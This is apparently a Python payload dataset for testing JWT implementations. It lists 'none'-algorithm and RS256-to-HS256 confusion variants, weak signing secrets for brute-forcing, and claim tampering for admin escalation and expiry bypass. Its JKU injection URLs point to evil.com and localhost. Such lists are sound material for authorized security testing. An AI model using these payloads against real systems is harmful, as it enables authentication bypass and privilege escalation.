"""
JWT Security Analysis Payload Dataset
For authorized security testing only.
"""

# Algorithm confusion attacks
ALGORITHM_ATTACKS = [
    # none algorithm — bypass signature verification
    {"alg": "none", "name": "none_lowercase"},
    {"alg": "None", "name": "none_capitalized"},
    {"alg": "NONE", "name": "none_uppercase"},
    {"alg": "nOnE", "name": "none_mixed"},
    # Algorithm switching (RS256 → HS256)
    {"alg": "HS256", "name": "rs256_to_hs256"},
    {"alg": "HS384", "name": "rs256_to_hs384"},
    {"alg": "HS512", "name": "rs256_to_hs512"},
]

# Weak secrets for HS256 brute-force
WEAK_SECRETS = [
    "secret", "password", "123456", "admin", "key",
    "jwt_secret", "changeme", "test", "1234567890",
    "your-256-bit-secret", "mysecretkey", "default",
    "supersecret", "my-secret", "jwt-secret",
    "s3cr3t", "token", "auth", "hmac-secret",
    "secretkey", "my_secret_key", "signing-key",
    "private-key", "development", "production",
]

# Claim manipulation payloads
CLAIM_MANIPULATIONS = [
    # Role escalation
    {"field": "role", "original": "user", "tampered": "admin"},
    {"field": "role", "original": "user", "tampered": "administrator"},
    {"field": "admin", "original": False, "tampered": True},
    {"field": "is_admin", "original": False, "tampered": True},
    {"field": "isAdmin", "original": False, "tampered": True},
    # User ID manipulation
    {"field": "sub", "original": "user123", "tampered": "admin"},
    {"field": "user_id", "original": 2, "tampered": 1},
    {"field": "uid", "original": 2, "tampered": 1},
    # Email manipulation
    {"field": "email", "original": "user@test.com", "tampered": "admin@juice-sh.op"},
    # Expiration bypass
    {"field": "exp", "original": "current", "tampered": 9999999999},
    # Audience/issuer manipulation
    {"field": "aud", "original": "app", "tampered": "admin-panel"},
]

# Known JWT vulnerabilities to check
CHECKS = [
    "algorithm_none",           # Accept 'none' algorithm
    "algorithm_confusion",      # RS256 → HS256 with public key as secret
    "weak_secret",              # Brute-force HS256 secret
    "missing_expiration",       # No 'exp' claim
    "expired_token_accepted",   # Expired tokens still work
    "missing_issuer",           # No 'iss' claim
    "claim_manipulation",       # Modified claims accepted
    "key_id_injection",         # 'kid' header injection
    "jwk_injection",            # Embedded JWK in header
]

# JKU/X5U injection URLs
JKU_PAYLOADS = [
    "http://evil.com/.well-known/jwks.json",
    "http://localhost/.well-known/jwks.json",
    "http://127.0.0.1/jwks.json",
]
